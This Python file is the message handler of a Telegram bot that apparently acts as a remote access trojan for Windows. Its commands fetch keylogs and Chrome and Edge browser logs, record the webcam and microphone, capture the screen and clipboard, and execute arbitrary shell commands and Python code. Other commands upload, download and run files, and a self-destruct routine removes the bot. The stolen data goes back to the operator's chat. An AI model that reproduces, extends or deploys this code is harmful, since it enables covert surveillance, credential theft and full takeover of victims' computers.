import logging
from commands import *
from aiogram import Bot
import asyncio
from aiogram.types import InlineKeyboardButton, InlineKeyboardMarkup
from aiogram.types import Message, FSInputFile, CallbackQuery
from aiogram.fsm.context import FSMContext
from states import *
from state_handlers import handle_states
from utils import send_safe_message, send_safe_document, send_file_and_cleanup, send_screenshot_with_caption


def build_keyboard(page_number=0):
    keyboard_buttons = []
    for text, callback in HOTKEY_PAGES[page_number]:
        keyboard_buttons.append([InlineKeyboardButton(text=text, callback_data=callback)])
    return InlineKeyboardMarkup(inline_keyboard=keyboard_buttons)


async def handle_hotkey_callback(callback: CallbackQuery, bot: Bot):
    data = callback.data

    if data.startswith("page_"):
        page_number = int(data.split("_")[1])
        await callback.message.edit_text(
            "🖥️ <b>Windows Hotkeys</b>\n\n"
            "Click the desired combination to execute:",
            reply_markup=build_keyboard(page_number),
            parse_mode="HTML"
        )
        await callback.answer()
        return

    try:
        result = execute_hotkey(data)
        await callback.answer(result, show_alert=False)
        await callback.message.edit_text(
            f"🖥️ <b>Windows Hotkeys</b>\n\n"
            f"✅ Executed: <code>{data}</code>\n\n"
            f"Click another combination to execute:",
            reply_markup=build_keyboard(0),
            parse_mode="HTML"
        )
    except Exception as e:
        await callback.answer(f"❌ Error: {e}", show_alert=True)


async def handle_message(message: Message, bot: Bot, state: FSMContext):
    chat_id = message.chat.id
    if not checkchat_id(chat_id):
        return

    # Check state before processing files
    current_state = await state.get_state()

    # Handle documents
    if message.document:
        try:
            if current_state == DownloadFile.waiting_for_file.state:
                file_id = message.document.file_id
                file_name = message.document.file_name
                save_path = os.path.join(SCRIPTS_DIR, file_name)
                file = await bot.get_file(file_id)
                await bot.download_file(file.file_path, save_path)
                await bot.send_message(chat_id, f"✅ File {file_name} successfully saved to {save_path}")
                await state.clear()
                return

            file_id = message.document.file_id
            file_name = message.document.file_name
            save_path = os.path.join(SCRIPTS_DIR, file_name)
            file = await bot.get_file(file_id)
            await bot.download_file(file.file_path, save_path)
            await bot.send_message(chat_id, f"File {file_name} successfully saved!")
        except Exception as e:
            logging.error(f"File download error: {e}")
            await bot.send_message(chat_id, f"Error: {e}")
        return

    # Handle photos
    if message.photo:
        try:
            if current_state == ClickImage.waiting_for_photo.state:
                photo = message.photo[-1]
                file_id = photo.file_id
                save_path = os.path.join(SCRIPTS_DIR, 'CLICK.png')
                file = await bot.get_file(file_id)
                await bot.download_file(file.file_path, save_path)
                result = await asyncio.to_thread(click_image)
                await bot.send_message(chat_id, result)
                await send_screenshot_with_caption(bot, chat_id, "📸 Screen after clicking on image")
                await state.clear()
                return
        except Exception as e:
            logging.error(f"Photo download error: {e}")
            await bot.send_message(chat_id, f"❌ Photo save error: {e}")
        return

    if not message.text:
        return

    command = message.text.strip()
    response = ''

    # Handle states
    state_handled = await handle_states(message, bot, state, command)
    if state_handled:
        return

    # Regular commands
    try:
        if command == '/start':
            response = get_start_message()

        elif command == '/click_image':
            await state.set_state(ClickImage.waiting_for_photo)
            response = '🖼️ Send a photo with the image to click on:'

        elif command == '/ping':
            response = ping()

        elif command == '/pc_info':
            response = get_pc_info()

        elif command == '/clipboard_get':
            ok, data = get_clipboard_text()
            response = data if ok else data

        elif command == '/mic_record':
            await state.set_state(MicRecord.waiting_for_seconds)
            response = 'For how many seconds to record audio? (max 300):'

        elif command == '/processes':
            response = get_processes()

        elif command == '/kill':
            await state.set_state(KillProcess.waiting_for_pid)
            response = 'Enter the PID of the process to terminate:'

        elif command == '/beep':
            response = beep_sound()

        elif command == '/drives':
            response = get_drives()

        elif command == '/webcam_record':
            await state.set_state(WebcamRecord.waiting_for_seconds)
            response = '🎥 For how many seconds to record webcam video? (max 60):'

        elif command == '/close_tabs':
            response = close_all_tabs()
            await send_safe_message(bot, chat_id, response)
            await send_screenshot_with_caption(bot, chat_id, "📸 Screen after closing windows")
            response = None

        elif command == '/hot_keys':
            await bot.send_message(
                chat_id,
                "🖥️ <b>Windows Hotkeys</b>\n\n"
                "Click the desired combination to execute:",
                reply_markup=build_keyboard(0),
                parse_mode="HTML"
            )
            return

        elif command == '/ip_info':
            info = get_ip_info()
            await bot.send_location(chat_id, *info['location'])
            response = info['text']

        elif command == '/cmd_exec':
            await state.set_state(CmdExec.waiting_for_command)
            response = '💻 Enter the command to execute:'

        elif command == '/python_exec':
            await state.set_state(PythonExec.waiting_for_code)
            response = '🐍 Enter Python code to execute:'

        elif command == '/capture_pc':
            path, response = capture_pc()
            await send_file_and_cleanup(bot, chat_id, path)
            response = None

        elif command == '/video_pc':
            await state.set_state(VideoPc.waiting_for_seconds)
            response = '🎥 For how many seconds to record video? (max 500):'

        elif command == '/capture_webcam':
            path = capture_webcam()
            if path:
                await send_file_and_cleanup(bot, chat_id, path)
            else:
                response = '❌ Camera capture error'

        elif command == '/msg_box':
            await state.set_state(MsgBox.waiting_for_text)
            response = '💬 Enter the message text:'

        elif command == '/message_write':
            await state.set_state(MessageWrite.waiting_for_text)
            response = '✏️ Enter the text to type:'

        elif command == '/move_mouse_coord':
            await state.set_state(MoveMouseCoord.waiting_for_coords)
            response = '🎯 Enter coordinates x y (e.g. 500 300):'

        elif command == '/move_mouse':
            await state.set_state(MoveMouseDirection.waiting_for_direction)
            response = '🧭 Enter direction (left/right/up/down):'

        elif command == '/click_left_mouse':
            response = await asyncio.to_thread(click_left_mouse)
            await send_safe_message(bot, chat_id, response)
            await send_screenshot_with_caption(bot, chat_id, "📸 Screen after click")
            response = None

        elif command == '/click_right_mouse':
            response = await asyncio.to_thread(click_right_mouse)
            await send_safe_message(bot, chat_id, response)
            await send_screenshot_with_caption(bot, chat_id, "📸 Screen after click")
            response = None

        elif command == '/double_click':
            response = await asyncio.to_thread(double_click_left)
            await send_safe_message(bot, chat_id, response)
            await send_screenshot_with_caption(bot, chat_id, "📸 Screen after double click")
            response = None

        elif command == '/download':
            await state.set_state(Download.waiting_for_path)
            response = '📥 Enter the path to the file on the computer:'

        elif command == '/clipboard_set':
            await state.set_state(ClipboardSet.waiting_for_text)
            response = '📋 Enter the text to copy to clipboard:'

        elif command == '/download_file':
            await state.set_state(DownloadFile.waiting_for_file)
            response = '📁 Send the file you want to save on the computer:'

        elif command == '/run':
            await state.set_state(Run.waiting_for_path)
            response = '🚀 Enter the path to the file to run:'

        elif command == '/wallpaper':
            await state.set_state(Wallpaper.waiting_for_path)
            response = '🖼️ Enter the path to the image file or URL:'

        elif command == '/ls':
            await state.set_state(Ls.waiting_for_path)
            response = '📁 Enter the folder path (Enter - current):'

        elif command == '/open_browser':
            await state.set_state(OpenBrowser.waiting_for_url)
            response = '🌐 Enter URL:'

        elif command == '/shutdown':
            response = shutdown()

        elif command == '/reboot':
            response = reboot()

        elif command == '/keylogs':
            await send_safe_document(bot, chat_id, KEYLOG_FILE)
            get_keylog_file()
            response = None

        elif command == '/user_log':
            await send_safe_document(bot, chat_id, LOG_FILE)
            get_user_log_file()
            response = None

        elif command == '/chrome_log':
            result = get_browser_log(browser='chrome')
            if result and os.path.exists(result):
                await send_safe_document(bot, chat_id, result)
                os.remove(result)
            else:
                response = result

        elif command == '/edge_log':
            result = get_browser_log(browser='edge')
            if result and os.path.exists(result):
                await send_safe_document(bot, chat_id, result)
                os.remove(result)
            else:
                response = result

        elif command == '/self_destruct':
            response = confirm_self_destruct()

        elif command == '/destroy':
            response = remove_bot()
            await send_safe_message(bot, chat_id, response)
            await asyncio.sleep(1)
            os._exit(0)

        elif command == '/create_more_folders':
            await state.set_state(CreateMoreFolders.waiting_for_count)
            response = '📂 Enter the number of folders:'

    except Exception as e:
        response = f'⚠️ Error: {e}'

    if response:
        await send_safe_message(bot, chat_id, response)
